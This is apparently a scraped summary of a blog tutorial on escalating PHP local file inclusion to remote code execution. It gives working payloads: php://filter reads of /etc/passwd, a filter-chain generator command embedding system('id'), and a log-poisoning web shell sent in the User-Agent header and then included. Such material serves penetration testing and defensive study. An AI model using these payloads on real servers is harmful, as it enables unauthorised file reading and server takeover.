# Mostafa Lashin - Local File Inclusion to Remote Code Execution (RCE)
Source: https://medium.com/@lashin0x/local-file-inclusion-to-remote-code-execution-rce-bea0ec06342a
Scraped: 2026-11-29 (from search excerpt)

## Method 1: PHP wrappers
### php://filter (read source, bypass execution)
```
?page=php://filter/convert.base64-encode/resource=/etc/passwd
?page=php://filter/zlib.deflate/convert.base64-encode/resource=/etc/passwd   # compressed, for large/limited output
```
Decode locally (base64 -> optionally zlib.decompress(data, -15)). Use this to read PHP SOURCE (which `include` would otherwise execute, returning nothing).
### PHP filter CHAIN -> RCE
`php_filter_chain_generator.py --chain '<?php system("id");?>'` - builds a `php://filter/...` chain that makes the filter emit arbitrary bytes, turning a read-only LFI into code execution with NO file to write. The key modern LFI2RCE when poisoning isn't available.

## Method 2: server-side file poisoning (log poisoning)
### Apache/Nginx access log
1. Send a request with PHP in a logged field (e.g. `User-Agent: <?php system($_GET['cmd']); ?>`).
2. Include the log via the LFI: `?page=/var/log/apache2/access.log&cmd=id` (or `/var/log/nginx/access.log`). The injected PHP executes when the log is included.
Works only if the log is readable by PHP and the LFI reaches it.

## Lesson / pattern
Two routes from LFI to RCE: (1) wrappers - `php://filter` to leak source/find the pivot, `data://`/`expect://`/`php://input` for direct exec, and the filter-CHAIN for no-file RCE; (2) write-then-include - poison a server-written file (access/error log, session, /proc/self/environ, mail) with PHP, then include it. Always base64-read the app's own source first to map the next step.
